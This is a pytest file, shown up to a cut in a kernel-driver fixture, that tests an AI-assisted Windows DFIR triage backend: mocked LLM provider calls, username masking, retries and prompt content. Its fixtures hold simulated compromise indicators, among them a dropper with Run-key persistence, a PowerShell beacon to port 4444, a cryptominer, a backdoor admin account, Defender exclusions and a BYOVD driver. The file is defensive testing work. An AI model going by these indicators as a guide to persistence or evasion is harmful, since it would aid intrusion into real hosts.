import json
import sys
from pathlib import Path
from typing import Any, Dict, List

import httpx
from fastapi.testclient import TestClient

PROJECT_ROOT = Path(__file__).resolve().parent.parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from backend.main import app  # noqa: E402
from backend.modules import ai_analyst  # noqa: E402
from backend.modules.ai_analyst import (  # noqa: E402
    mask_windows_usernames,
    sanitize_triage_payload,
)
from backend.schemas import (  # noqa: E402
    AIAnalyzeResponse,
    AIChatResponse,
    AIModelsResponse,
    AITestResponse,
)

client = TestClient(app)


class _DummyResponse:
    def __init__(self, status_code: int, payload: Dict[str, Any]) -> None:
        self.status_code = status_code
        self._payload = payload
        self.text = json.dumps(payload)

    def json(self) -> Dict[str, Any]:
        return self._payload


def _patch_httpx_post(monkeypatch, handler):
    """Patch backend.modules.ai_analyst.httpx.Client so outbound provider calls run offline without affecting TestClient."""
    captured: List[Dict[str, Any]] = []

    class _FakeHttpxClient:
        def __init__(self, *args, **kwargs):
            self.timeout = kwargs.get("timeout")

        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

        def post(self, url, *args, **kwargs):
            captured.append({"method": "POST", "url": url, "headers": kwargs.get("headers") or {}, "json": kwargs.get("json")})
            return handler(url, kwargs)

        def get(self, url, *args, **kwargs):
            captured.append({"method": "GET", "url": url, "headers": kwargs.get("headers") or {}})
            return handler(url, kwargs)

    monkeypatch.setattr(ai_analyst.httpx, "Client", _FakeHttpxClient)
    return captured


def test_ai_test_connection_gemini_openai_claude(monkeypatch):
    def handler(url: str, kwargs: Dict[str, Any]):
        if "generativelanguage.googleapis.com" in url:
            return _DummyResponse(
                200,
                {"candidates": [{"content": {"parts": [{"text": "OK"}]}}]},
            )
        if "api.openai.com" in url:
            return _DummyResponse(
                200,
                {"choices": [{"message": {"content": "OK"}}]},
            )
        if "api.anthropic.com" in url:
            return _DummyResponse(
                200,
                {"content": [{"type": "text", "text": "OK"}]},
            )
        return _DummyResponse(404, {"error": "unexpected url"})

    captured = _patch_httpx_post(monkeypatch, handler)

    # 1. Gemini
    res_gemini = client.post(
        "/api/v1/ai/test-connection",
        json={"provider": "gemini", "api_key": "fake-gemini-key"},
    )
    assert res_gemini.status_code == 200
    parsed_g = AITestResponse.model_validate(res_gemini.json())
    assert parsed_g.success is True
    assert parsed_g.provider == "gemini"
    assert parsed_g.model == "gemini-3.5-flash-lite"
    assert "generativelanguage.googleapis.com/v1beta/models/gemini-3.5-flash-lite:generateContent?key=fake-gemini-key" in captured[0]["url"]

    # 2. OpenAI
    res_openai = client.post(
        "/api/v1/ai/test-connection",
        json={"provider": "openai", "api_key": "fake-openai-key", "model": "gpt-4o-mini"},
    )
    assert res_openai.status_code == 200
    parsed_o = AITestResponse.model_validate(res_openai.json())
    assert parsed_o.success is True
    assert parsed_o.provider == "openai"
    assert parsed_o.model == "gpt-4o-mini"
    assert captured[1]["headers"]["Authorization"] == "Bearer fake-openai-key"

    # 3. Claude
    res_claude = client.post(
        "/api/v1/ai/test-connection",
        json={"provider": "claude", "api_key": "fake-claude-key"},
    )
    assert res_claude.status_code == 200
    parsed_c = AITestResponse.model_validate(res_claude.json())
    assert parsed_c.success is True
    assert parsed_c.provider == "claude"
    assert parsed_c.model == "claude-3-5-sonnet-latest"
    assert captured[2]["headers"]["x-api-key"] == "fake-claude-key"
    assert captured[2]["headers"]["anthropic-version"] == "2023-06-01"


def test_ai_test_connection_handles_invalid_key(monkeypatch):
    def handler(url: str, kwargs: Dict[str, Any]):
        return _DummyResponse(401, {"error": {"message": "Incorrect API key provided"}})

    _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/test-connection",
        json={"provider": "openai", "api_key": "bad-key"},
    )
    assert res.status_code == 200
    parsed = AITestResponse.model_validate(res.json())
    assert parsed.success is False
    assert "Authentication failed" in parsed.message


def test_ai_analyze_returns_valid_schema_and_masks_usernames(monkeypatch):
    llm_json = {
        "risk_score": 78,
        "risk_level": "High",
        "executive_summary": "Suspicious unsigned binary and user-profile persistence detected.",
        "key_findings": [
            {
                "title": "Unsigned Binary Running from AppData",
                "severity": "High",
                "explanation": "dropper.exe is unsigned and executing from a user-writable AppData directory.",
            }
        ],
        "remediation_steps": [
            {
                "action": "Inspect and terminate the suspicious process if unauthorized.",
                "command_hint": "Get-Process -Name dropper | Stop-Process -Force",
            }
        ],
    }

    # Wrap in markdown fences to verify stripping works
    fenced_reply = f"```json\n{json.dumps(llm_json)}\n```"

    def handler(url: str, kwargs: Dict[str, Any]):
        return _DummyResponse(
            200,
            {"candidates": [{"content": {"parts": [{"text": fenced_reply}]}}]},
        )

    captured = _patch_httpx_post(monkeypatch, handler)

    triage_payload = {
        "system_info": {
            "os_info": {
                "name": "Windows 11 Pro",
                "version": "10.0.22631",
                "build": "22631",
                "architecture": "AMD64",
                "hostname": "WORKSTATION-01",
                "uptime": "1d 4h",
            },
            "security_status": {
                "is_admin": True,
                "defender_status": "Active",
                "firewall_status": "Active",
            },
        },
        "signature_check": {
            "total_scanned": 2,
            "valid_signed_count": 1,
            "unsigned_or_invalid_count": 1,
            "files": [
                {
                    "process_names": ["explorer.exe"],
                    "file_path": r"C:\Windows\explorer.exe",
                    "sha256": "a" * 64,
                    "signature_status": "Valid",
                    "signer": "Microsoft Windows",
                    "is_suspicious": False,
                },
                {
                    "process_names": ["dropper.exe"],
                    "file_path": r"C:\Users\AliceSmith\AppData\Local\Temp\dropper.exe",
                    "sha256": "b" * 64,
                    "signature_status": "NotSigned",
                    "signer": "Unsigned",
                    "is_suspicious": True,
                },
            ],
        },
        "anomaly_scan": {
            "total_processes_inspected": 85,
            "high_risk_count": 1,
            "medium_risk_count": 0,
            "low_risk_count": 0,
            "findings": [
                {
                    "severity": "High",
                    "category": "Suspicious Path",
                    "process_name": "dropper.exe",
                    "pid": 4412,
                    "reason": "Executable running from Temp folder",
                    "evidence": r"C:\Users\AliceSmith\AppData\Local\Temp\dropper.exe",
                }
            ],
            "persistence_entries": [
                {
                    "name": "OneDrive",
                    "location": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                    "command": r"C:\Program Files\Microsoft OneDrive\OneDrive.exe",
                    "is_suspicious": False,
                },
                {
                    "name": "UpdaterHelper",
                    "location": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                    "command": r"C:\Users\AliceSmith\AppData\Roaming\dropper.exe --silent",
                    "is_suspicious": True,
                },
            ],
        },
    }

    res = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "gemini",
            "api_key": "fake-gemini-key",
            "triage_payload": triage_payload,
        },
    )
    assert res.status_code == 200
    parsed = AIAnalyzeResponse.model_validate(res.json())
    assert parsed.risk_score == 78
    assert parsed.risk_level == "High"
    assert len(parsed.key_findings) == 1
    assert parsed.remediation_steps[0].command_hint == "Get-Process -Name dropper | Stop-Process -Force"

    # Verify outbound payload masked username and preserved full 4-module telemetry (including Valid binaries & Normal persistence)
    sent_text = captured[0]["json"]["contents"][0]["parts"][0]["text"]
    assert "AliceSmith" not in sent_text
    assert r"C:\\Users\\<REDACTED>\\AppData\\Local\\Temp\\dropper.exe" in sent_text
    assert "explorer.exe" in sent_text
    assert "OneDrive" in sent_text
    assert "UpdaterHelper" in sent_text


def test_ai_analyze_fallback_on_malformed_json(monkeypatch):
    def handler(url: str, kwargs: Dict[str, Any]):
        return _DummyResponse(
            200,
            {"choices": [{"message": {"content": "This is not valid JSON output."}}]},
        )

    _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "triage_payload": {},
        },
    )
    assert res.status_code == 200
    parsed = AIAnalyzeResponse.model_validate(res.json())
    assert parsed.risk_score == 0
    assert parsed.risk_level == "Medium"
    assert "non-JSON" in parsed.executive_summary


def test_ai_chat_returns_valid_response_and_masks_context(monkeypatch):
    def handler(url: str, kwargs: Dict[str, Any]):
        return _DummyResponse(
            200,
            {
                "content": [
                    {
                        "type": "text",
                        "text": "The binary in AppData\\Roaming warrants immediate hash verification and process inspection.",
                    }
                ]
            },
        )

    captured = _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "claude",
            "api_key": "fake-claude-key",
            "message": r"Should I worry about C:\Users\BobJones\AppData\Roaming\helper.exe?",
            "history": [
                {"role": "user", "content": "Hello analyst."},
                {"role": "assistant", "content": "Ready to assist with Windows DFIR triage."},
            ],
            "triage_context": {
                "anomaly_scan": {
                    "total_processes_inspected": 10,
                    "high_risk_count": 1,
                    "medium_risk_count": 0,
                    "low_risk_count": 0,
                    "findings": [
                        {
                            "severity": "High",
                            "category": "Suspicious Path",
                            "process_name": "helper.exe",
                            "pid": 1234,
                            "reason": "User profile binary",
                            "evidence": r"C:\Users\BobJones\AppData\Roaming\helper.exe",
                        }
                    ],
                    "persistence_entries": [],
                }
            },
        },
    )
    assert res.status_code == 200
    parsed = AIChatResponse.model_validate(res.json())
    assert parsed.provider == "claude"
    assert parsed.model == "claude-3-5-sonnet-latest"
    assert "hash verification" in parsed.reply

    sent_payload = json.dumps(captured[0]["json"])
    assert "BobJones" not in sent_payload
    assert r"C:\\Users\\<REDACTED>\\AppData\\Roaming\\helper.exe" in sent_payload


def test_username_masking_unit():
    assert (
        mask_windows_usernames(r"C:\Users\JohnDoe\AppData\Local\evil.exe")
        == r"C:\Users\<REDACTED>\AppData\Local\evil.exe"
    )
    assert (
        mask_windows_usernames(r"C:\Users\Public\Downloads\payload.exe")
        == r"C:\Users\Public\Downloads\payload.exe"
    )
    sanitized = sanitize_triage_payload(
        {
            "focused_item": r"C:\Users\Jane.Doe\Desktop\script.ps1",
        }
    )
    assert sanitized["focused_item"] == r"C:\Users\<REDACTED>\Desktop\script.ps1"


def test_ai_models_endpoint_gemini_openai_claude(monkeypatch):
    def handler(url: str, kwargs: Dict[str, Any]):
        if "generativelanguage.googleapis.com" in url:
            return _DummyResponse(
                200,
                {
                    "models": [
                        {
                            "name": "models/text-embedding-004",
                            "supportedGenerationMethods": ["embedContent"],
                        },
                        {
                            "name": "models/gemini-1.5-pro",
                            "supportedGenerationMethods": ["generateContent", "countTokens"],
                        },
                        {
                            "name": "models/gemini-2.5-flash",
                            "supportedGenerationMethods": ["generateContent"],
                        },
                        {
                            "name": "models/gemini-3-pro",
                            "supportedGenerationMethods": ["generateContent"],
                        },
                        {
                            "name": "models/gemini-3.5-flash-lite",
                            "supportedGenerationMethods": ["generateContent"],
                        },
                        {
                            "name": "models/gemini-2.0-flash",
                            "supportedGenerationMethods": ["generateContent"],
                        },
                    ]
                },
            )
        if "api.openai.com" in url:
            return _DummyResponse(
                200,
                {
                    "data": [
                        {"id": "text-embedding-3-large"},
                        {"id": "whisper-1"},
                        {"id": "gpt-4o-realtime-preview"},
                        {"id": "gpt-4o-audio-preview"},
                        {"id": "gpt-4o-transcribe"},
                        {"id": "gpt-image-1"},
                        {"id": "tts-1"},
                        {"id": "o3-mini"},
                        {"id": "gpt-4o-mini"},
                        {"id": "gpt-4o"},
                        {"id": "o1-preview"},
                    ]
                },
            )
        if "api.anthropic.com" in url:
            return _DummyResponse(
                200,
                {
                    "data": [
                        {"id": "claude-3-7-sonnet-20250219"},
                        {"id": "claude-3-5-sonnet-20241022"},
                        {"id": "claude-3-5-haiku-20241022"},
                    ]
                },
            )
        return _DummyResponse(404, {"error": "unexpected url"})

    captured = _patch_httpx_post(monkeypatch, handler)

    # 1. Gemini: filters generateContent, strips models/, prioritizes 3.5 -> 3 -> 2.5 -> 2.0 -> 1.5
    res_g = client.post(
        "/api/v1/ai/models",
        json={"provider": "gemini", "api_key": "fake-gemini-key"},
    )
    assert res_g.status_code == 200
    parsed_g = AIModelsResponse.model_validate(res_g.json())
    assert parsed_g.success is True
    assert parsed_g.provider == "gemini"
    assert parsed_g.models == [
        "gemini-3.5-flash-lite",
        "gemini-3-pro",
        "gemini-2.5-flash",
        "gemini-2.0-flash",
        "gemini-1.5-pro",
    ]
    assert "text-embedding-004" not in parsed_g.models
    assert captured[0]["method"] == "GET"
    assert "generativelanguage.googleapis.com/v1beta/models?key=fake-gemini-key" in captured[0]["url"]

    # 2. OpenAI: filters chat/reasoning models, excludes audio/realtime/tts/whisper/embedding/image/transcribe
    res_o = client.post(
        "/api/v1/ai/models",
        json={"provider": "openai", "api_key": "fake-openai-key"},
    )
    assert res_o.status_code == 200
    parsed_o = AIModelsResponse.model_validate(res_o.json())
    assert parsed_o.success is True
    assert parsed_o.provider == "openai"
    assert parsed_o.models == ["gpt-4o", "gpt-4o-mini", "o3-mini", "o1-preview"]
    assert captured[1]["headers"]["Authorization"] == "Bearer fake-openai-key"

    # 3. Claude: extracts id list with required headers
    res_c = client.post(
        "/api/v1/ai/models",
        json={"provider": "claude", "api_key": "fake-claude-key"},
    )
    assert res_c.status_code == 200
    parsed_c = AIModelsResponse.model_validate(res_c.json())
    assert parsed_c.success is True
    assert parsed_c.provider == "claude"
    assert parsed_c.models == [
        "claude-3-7-sonnet-20250219",
        "claude-3-5-sonnet-20241022",
        "claude-3-5-haiku-20241022",
    ]
    assert captured[2]["headers"]["x-api-key"] == "fake-claude-key"
    assert captured[2]["headers"]["anthropic-version"] == "2023-06-01"


def test_ai_models_endpoint_handles_invalid_key(monkeypatch):
    def handler(url: str, kwargs: Dict[str, Any]):
        return _DummyResponse(401, {"error": {"message": "Invalid API key"}})

    _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/models",
        json={"provider": "openai", "api_key": "bad-key"},
    )
    assert res.status_code == 200
    parsed = AIModelsResponse.model_validate(res.json())
    assert parsed.success is False
    assert parsed.models == []
    assert "Authentication failed" in parsed.message


def test_ai_provider_retries_on_transient_503(monkeypatch):
    attempts = {"count": 0}
    sleep_calls: List[float] = []

    def fake_sleep(seconds: float):
        sleep_calls.append(seconds)

    monkeypatch.setattr(ai_analyst.time, "sleep", fake_sleep)

    def handler(url: str, kwargs: Dict[str, Any]):
        attempts["count"] += 1
        if attempts["count"] == 1:
            return _DummyResponse(503, {"error": {"message": "Model overloaded"}})
        return _DummyResponse(
            200,
            {"candidates": [{"content": {"parts": [{"text": "OK"}]}}]},
        )

    _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/test-connection",
        json={"provider": "gemini", "api_key": "fake-gemini-key"},
    )
    assert res.status_code == 200
    parsed = AITestResponse.model_validate(res.json())
    assert parsed.success is True
    assert attempts["count"] == 2
    assert sleep_calls == [ai_analyst.RETRY_DELAY_SECONDS]


def test_sanitize_triage_payload_preserves_full_4_module_telemetry_and_masks_usernames():
    raw_payload = {
        "system_info": {
            "os_info": {
                "name": "Windows 11 Pro",
                "version": "10.0.22631",
                "build": "22631",
                "architecture": "AMD64",
                "hostname": "SOC-HOST-01",
                "uptime": "2d 6h",
            },
            "security_status": {
                "is_admin": True,
                "defender_status": "Active",
                "firewall_status": "Active",
            },
            "hardware_info": {
                "cpu_model": "Intel Core i7",
                "total_ram_gb": 32.0,
                "ram_usage_percent": 45.2,
            },
        },
        "signature_check": {
            "total_scanned": 3,
            "valid_signed_count": 2,
            "unsigned_or_invalid_count": 1,
            "files": [
                {
                    "process_names": ["AnyDesk.exe"],
                    "file_path": r"C:\Users\JaneDoe\AppData\Local\Programs\AnyDesk\AnyDesk.exe",
                    "sha256": "1" * 64,
                    "signature_status": "Valid",
                    "signer": "philandro Software GmbH",
                    "is_suspicious": False,
                },
                # Duplicate Valid entry to confirm deduplication
                {
                    "process_names": ["AnyDesk.exe"],
                    "file_path": r"C:\Users\JaneDoe\AppData\Local\Programs\AnyDesk\AnyDesk.exe",
                    "sha256": "1" * 64,
                    "signature_status": "Valid",
                    "signer": "philandro Software GmbH",
                    "is_suspicious": False,
                },
                {
                    "process_names": ["payload.exe"],
                    "file_path": r"C:\Users\JaneDoe\AppData\Local\Temp\payload.exe",
                    "sha256": "2" * 64,
                    "signature_status": "NotSigned",
                    "signer": "Unsigned",
                    "is_suspicious": True,
                },
            ],
        },
        "anomaly_scan": {
            "total_processes_inspected": 110,
            "high_risk_count": 1,
            "medium_risk_count": 0,
            "low_risk_count": 0,
            "findings": [
                {
                    "severity": "High",
                    "category": "Suspicious Path",
                    "process_name": "payload.exe",
                    "pid": 5120,
                    "reason": "Temp directory execution",
                    "evidence": r"C:\Users\JaneDoe\AppData\Local\Temp\payload.exe",
                }
            ],
            "persistence_entries": [
                {
                    "name": "StealthCOMTask",
                    "location": r"Scheduled Task: \Microsoft\Custom\Sync",
                    "command": r"COM Handler: {12345678-1234-1234-1234-1234567890AB} -> C:\Users\JaneDoe\AppData\Roaming\sync_helper.dll",
                    "is_suspicious": False,
                },
                {
                    "name": "EvilRunKey",
                    "location": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                    "command": r"C:\Users\JaneDoe\AppData\Local\Temp\payload.exe --bg",
                    "is_suspicious": True,
                },
            ],
        },
        "network_monitor": {
            "is_capturing": True,
            "total_records": 2,
            "unique_external_ips": 2,
            "unique_processes": 2,
            "records": [
                {
                    "process_name": "svchost.exe",
                    "pid": 1024,
                    "exe_path": r"C:\Windows\System32\svchost.exe",
                    "process_context": "Services: BITS, wuauserv",
                    "protocol": "TCP",
                    "remote_ip": "198.51.100.42",
                    "remote_port": 443,
                    "domain": "relay.anydesk.com",
                    "hit_count": 7,
                    "first_seen": "12:00:01",
                    "last_seen": "12:05:10",
                    "status": "ESTABLISHED",
                    "is_external": True,
                    "is_suspicious": False,
                    "suspicious_reasons": [],
                },
                {
                    "process_name": "powershell.exe",
                    "pid": 7788,
                    "exe_path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "process_context": r"Args: -File C:\Users\JaneDoe\Documents\beacon.ps1",
                    "protocol": "TCP",
                    "remote_ip": "203.0.113.99",
                    "remote_port": 4444,
                    "domain": "",
                    "hit_count": 3,
                    "first_seen": "12:04:00",
                    "last_seen": "12:05:12",
                    "status": "SYN_SENT",
                    "is_external": True,
                    "is_suspicious": True,
                    "suspicious_reasons": ["Suspicious Port", "Stalled SYN_SENT"],
                },
            ],
            "listening_ports": [
                {
                    "pid": 4120,
                    "process_name": "AnyDesk.exe",
                    "process_context": r"Args: --service C:\Users\JaneDoe\AppData\Roaming\AnyDesk\service.conf",
                    "protocol": "TCP",
                    "bind_address": "0.0.0.0",
                    "local_port": 7070,
                    "scope": "All Interfaces",
                }
            ],
        },
    }

    sanitized = sanitize_triage_payload(raw_payload)
    serialized = json.dumps(sanitized)

    # 1. Usernames masked across ALL 4 modules
    assert "JaneDoe" not in serialized
    assert "<REDACTED>" in serialized

    # 2. Module 1 preserved
    assert sanitized["system_info"]["os_info"]["hostname"] == "SOC-HOST-01"
    assert sanitized["system_info"]["security_status"]["defender_status"] == "Active"
    assert sanitized["system_info"]["hardware_summary"]["total_ram_gb"] == 32.0

    # 3. Module 2 preserves flagged files AND deduplicated Valid signed binaries
    sig = sanitized["signature_check"]
    assert len(sig["flagged_files"]) == 1
    assert sig["flagged_files"][0]["file_path"] == r"C:\Users\<REDACTED>\AppData\Local\Temp\payload.exe"
    assert len(sig["valid_signed_binaries"]) == 1
    assert sig["valid_signed_binaries"][0] == {
        "process_name": "AnyDesk.exe",
        "signer": "philandro Software GmbH",
        "path": r"C:\Users\<REDACTED>\AppData\Local\Programs\AnyDesk\AnyDesk.exe",
    }

    # 4. Module 3 preserves ALL persistence entries (Normal + Suspicious) alongside findings
    anom = sanitized["anomaly_scan"]
    assert len(anom["findings"]) == 1
    assert len(anom["persistence_entries"]) == 2
    assert len(anom["suspicious_persistence_entries"]) == 1
    normal_entry = next(e for e in anom["persistence_entries"] if e["name"] == "StealthCOMTask")
    assert normal_entry["is_suspicious"] is False
    assert r"C:\Users\<REDACTED>\AppData\Roaming\sync_helper.dll" in normal_entry["command"]

    # 5. Module 4 preserves records (with process_context) and listening_ports
    net = sanitized["network_monitor"]
    assert net["total_records"] == 2
    assert len(net["records"]) == 2
    # Suspicious record prioritized first
    assert net["records"][0]["process_name"] == "powershell.exe"
    assert net["records"][0]["process_context"] == r"Args: -File C:\Users\<REDACTED>\Documents\beacon.ps1"
    assert net["records"][0]["suspicious_reasons"] == ["Suspicious Port", "Stalled SYN_SENT"]
    svchost_rec = next(r for r in net["records"] if r["process_name"] == "svchost.exe")
    assert svchost_rec["process_context"] == "Services: BITS, wuauserv"
    assert svchost_rec["domain"] == "relay.anydesk.com"

    assert len(net["listening_ports"]) == 1
    lp = net["listening_ports"][0]
    assert lp["process_name"] == "AnyDesk.exe"
    assert lp["bind_address"] == "0.0.0.0"
    assert lp["local_port"] == 7070
    assert lp["scope"] == "All Interfaces"
    assert lp["process_context"] == r"Args: --service C:\Users\<REDACTED>\AppData\Roaming\AnyDesk\service.conf"


def test_correlation_prompts_include_4_module_hunting_directives():
    for prompt in (ai_analyst.DFIR_ANALYZE_SYSTEM_PROMPT, ai_analyst.DFIR_CHAT_SYSTEM_PROMPT):
        assert "Valid" in prompt or "valid_signed_binaries" in prompt
        assert "Normal" in prompt
        assert "svchost.exe" in prompt
        assert "0.0.0.0" in prompt
        assert "[Signature + Network]" in prompt
        assert "[Persistence]" in prompt
        assert "[Listening Port]" in prompt
        assert "top_resource_consumers" in prompt
        assert "Unusual Memory for System Tool" in prompt


def test_sanitize_triage_payload_preserves_top_resource_consumers_and_masks_exe_path():
    raw_payload = {
        "system_info": {
            "os_info": {
                "name": "Windows 11",
                "version": "10.0.22631",
                "build": "22631",
                "architecture": "AMD64",
                "hostname": "DFIR-HOST",
                "uptime": "4h 12m",
            },
            "top_resource_consumers": [
                {
                    "pid": 4420,
                    "name": "xmrig.exe",
                    "cpu_percent": 68.5,
                    "memory_mb": 340.2,
                    "memory_percent": 2.1,
                    "disk_read_mb_s": 0.1,
                    "disk_write_mb_s": 0.05,
                    "exe_path": r"C:\Users\SecretAnalyst\AppData\Local\Temp\xmrig.exe",
                    "resource_flags": ["High CPU"],
                },
                {
                    "pid": 5510,
                    "name": "rundll32.exe",
                    "cpu_percent": 3.2,
                    "memory_mb": 220.0,
                    "memory_percent": 1.4,
                    "disk_read_mb_s": 0.0,
                    "disk_write_mb_s": 0.0,
                    "exe_path": r"C:\Windows\System32\rundll32.exe",
                    "resource_flags": ["Unusual Memory for System Tool"],
                },
            ],
        }
    }

    sanitized = sanitize_triage_payload(raw_payload)
    consumers = sanitized["system_info"]["top_resource_consumers"]
    assert len(consumers) == 2
    assert consumers[0]["pid"] == 4420
    assert consumers[0]["name"] == "xmrig.exe"
    assert consumers[0]["cpu_percent"] == 68.5
    assert consumers[0]["exe_path"] == r"C:\Users\<REDACTED>\AppData\Local\Temp\xmrig.exe"
    assert consumers[0]["resource_flags"] == ["High CPU"]
    assert "SecretAnalyst" not in json.dumps(sanitized)
    assert consumers[1]["resource_flags"] == ["Unusual Memory for System Tool"]


def test_ai_language_tr_injects_turkish_instruction_and_en_is_default(monkeypatch):
    llm_json = {
        "risk_score": 20,
        "risk_level": "Low",
        "executive_summary": "Sistem normal gorunuyor.",
        "key_findings": [],
        "remediation_steps": [],
    }

    def handler(url: str, kwargs: Dict[str, Any]):
        if "generativelanguage.googleapis.com" in url:
            return _DummyResponse(
                200,
                {"candidates": [{"content": {"parts": [{"text": json.dumps(llm_json)}]}}]},
            )
        if "api.openai.com" in url:
            return _DummyResponse(
                200,
                {"choices": [{"message": {"content": "Turkce yanit."}}]},
            )
        return _DummyResponse(404, {"error": "unexpected url"})

    captured = _patch_httpx_post(monkeypatch, handler)

    # 1. Analyze with default language ("en") -> no Turkish instruction
    res_en = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "gemini",
            "api_key": "fake-gemini-key",
            "triage_payload": {},
        },
    )
    assert res_en.status_code == 200
    sys_en = captured[0]["json"]["system_instruction"]["parts"][0]["text"]
    assert ai_analyst.TURKISH_RESPONSE_INSTRUCTION not in sys_en

    # 2. Analyze with language="tr" -> Turkish instruction injected
    res_tr = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "gemini",
            "api_key": "fake-gemini-key",
            "triage_payload": {},
            "language": "tr",
        },
    )
    assert res_tr.status_code == 200
    sys_tr = captured[1]["json"]["system_instruction"]["parts"][0]["text"]
    assert ai_analyst.TURKISH_RESPONSE_INSTRUCTION in sys_tr

    # 3. Chat with default language ("en") -> no Turkish instruction
    res_chat_en = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "message": "Check host posture.",
        },
    )
    assert res_chat_en.status_code == 200
    chat_sys_en = captured[2]["json"]["messages"][0]["content"]
    assert ai_analyst.TURKISH_RESPONSE_INSTRUCTION not in chat_sys_en

    # 4. Chat with language="tr" -> Turkish instruction injected
    res_chat_tr = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "openai",
            "api_key": "fake-openai-key",
            "message": "Sistem durumunu kontrol et.",
            "language": "tr",
        },
    )
    assert res_chat_tr.status_code == 200
    chat_sys_tr = captured[3]["json"]["messages"][0]["content"]
    assert ai_analyst.TURKISH_RESPONSE_INSTRUCTION in chat_sys_tr


def test_sanitize_triage_payload_includes_user_accounts_and_masks_defender_exclusions():
    raw_payload = {
        "system_info": {
            "os_info": {
                "name": "Windows 11",
                "version": "10.0.22631",
                "build": "22631",
                "architecture": "AMD64",
                "hostname": "DFIR-WORKSTATION",
                "uptime": "1d 2h",
            },
            "user_accounts": [
                {
                    "username": "AdminBackdoor",
                    "domain": "DFIR-WORKSTATION",
                    "is_admin": True,
                    "is_enabled": True,
                    "session_state": "Active",
                    "session_type": "RDP",
                    "remote_ip": "192.168.10.55",
                    "session_id": 2,
                },
                {
                    "username": "Guest",
                    "domain": "",
                    "is_admin": False,
                    "is_enabled": True,
                    "session_state": "Offline",
                    "session_type": "",
                    "remote_ip": "",
                    "session_id": None,
                },
            ],
            "defender_exclusions": {
                "paths": [
                    r"C:\Users\SecretAnalyst\AppData\Local\Temp",
                    r"C:\Users\Public\Staging",
                ],
                "processes": ["powershell.exe"],
                "extensions": [".ps1", ".exe"],
                "access_restricted": False,
            },
        }
    }

    sanitized = sanitize_triage_payload(raw_payload)
    serialized = json.dumps(sanitized)

    assert "SecretAnalyst" not in serialized
    sys_sanitized = sanitized["system_info"]
    assert len(sys_sanitized["user_accounts"]) == 2
    assert sys_sanitized["user_accounts"][0]["username"] == "AdminBackdoor"
    assert sys_sanitized["user_accounts"][0]["remote_ip"] == "192.168.10.55"
    assert sys_sanitized["user_accounts"][1]["username"] == "Guest"

    excl = sys_sanitized["defender_exclusions"]
    assert excl["paths"] == [
        r"C:\Users\<REDACTED>\AppData\Local\Temp",
        r"C:\Users\Public\Staging",
    ]
    assert excl["processes"] == ["powershell.exe"]
    assert excl["extensions"] == [".ps1", ".exe"]
    assert excl["access_restricted"] is False

    for prompt in (ai_analyst.DFIR_ANALYZE_SYSTEM_PROMPT, ai_analyst.DFIR_CHAT_SYSTEM_PROMPT):
        assert "user_accounts" in prompt
        assert "defender_exclusions" in prompt
        assert "Guest" in prompt
        assert "powershell.exe" in prompt


def test_sanitize_triage_payload_includes_event_logs_and_masks_usernames():
    raw_payload = {
        "event_logs": {
            "hours_scanned": 72,
            "total_events": 2,
            "critical_count": 1,
            "high_count": 1,
            "log_cleared_count": 1,
            "new_service_count": 1,
            "failed_logon_count": 4,
            "rdp_logon_count": 0,
            "suspicious_ps_count": 0,
            "security_log_restricted": False,
            "events": [
                {
                    "timestamp": "2026-11-24 12:00:00",
                    "event_id": 7045,
                    "log_name": "System",
                    "category": "New Service",
                    "severity": "High",
                    "summary": r"New service installed from C:\Users\SecretInvestigator\Temp\svc.exe",
                    "details": r"ImagePath: C:\Users\SecretInvestigator\AppData\Local\Temp\svc.exe",
                    "username": "LocalSystem",
                    "source_ip": "",
                },
                {
                    "timestamp": "2026-11-24 12:05:00",
                    "event_id": 1102,
                    "log_name": "Security",
                    "category": "Log Cleared",
                    "severity": "Critical",
                    "summary": "Security audit log cleared",
                    "details": "The audit log was cleared.",
                    "username": "Admin",
                    "source_ip": "",
                },
            ],
        }
    }

    sanitized = sanitize_triage_payload(raw_payload)
    serialized = json.dumps(sanitized)
    assert "SecretInvestigator" not in serialized
    assert r"C:\\Users\\<REDACTED>\\AppData\\Local\\Temp\\svc.exe" in serialized

    ev = sanitized["event_logs"]
    assert ev["hours_scanned"] == 72
    assert ev["log_cleared_count"] == 1
    assert ev["new_service_count"] == 1
    assert ev["failed_logon_count"] == 4
    assert len(ev["events"]) == 2
    # Critical prioritized first
    assert ev["events"][0]["event_id"] == 1102
    assert ev["events"][1]["event_id"] == 7045

    for prompt in (ai_analyst.DFIR_ANALYZE_SYSTEM_PROMPT, ai_analyst.DFIR_CHAT_SYSTEM_PROMPT):
        assert "event_logs" in prompt
        assert "7045" in prompt
        assert "4104" in prompt
        assert "1102" in prompt
        assert "104" in prompt


def test_sanitize_triage_payload_includes_kernel_drivers_proxy_dns_and_stealth_persistence():
    raw_payload = {
        "signature_check": {
            "total_scanned": 1,
            "valid_signed_count": 1,
            "unsigned_or_invalid_count": 0,
            "files": [],
            "kernel_drivers": [
                {
                    "name": "evil_byovd",
                    "display_name": "Evil BYOVD Driver",
                    "path": r"C:\Users\SensitiveAnalyst\AppData\Local\Temp\evil_byovd.sys",
                    "state": "Running",
                    "signature_status": "Unsigned",
                    "signer": "Unsigned",
                    "is_non_standard_path": True,
                    "is_suspicious": True,
                },
                {
                    "name": "ntfs",
                    "display_name": "NTFS",
                    "path": r"C:\Windows\System32\drivers\ntfs.sys",
                    "state": "Running",
                    "signature_status": "Valid",
                    "signer": "Microsoft Windows",
                    "is_non_standard_path": False,
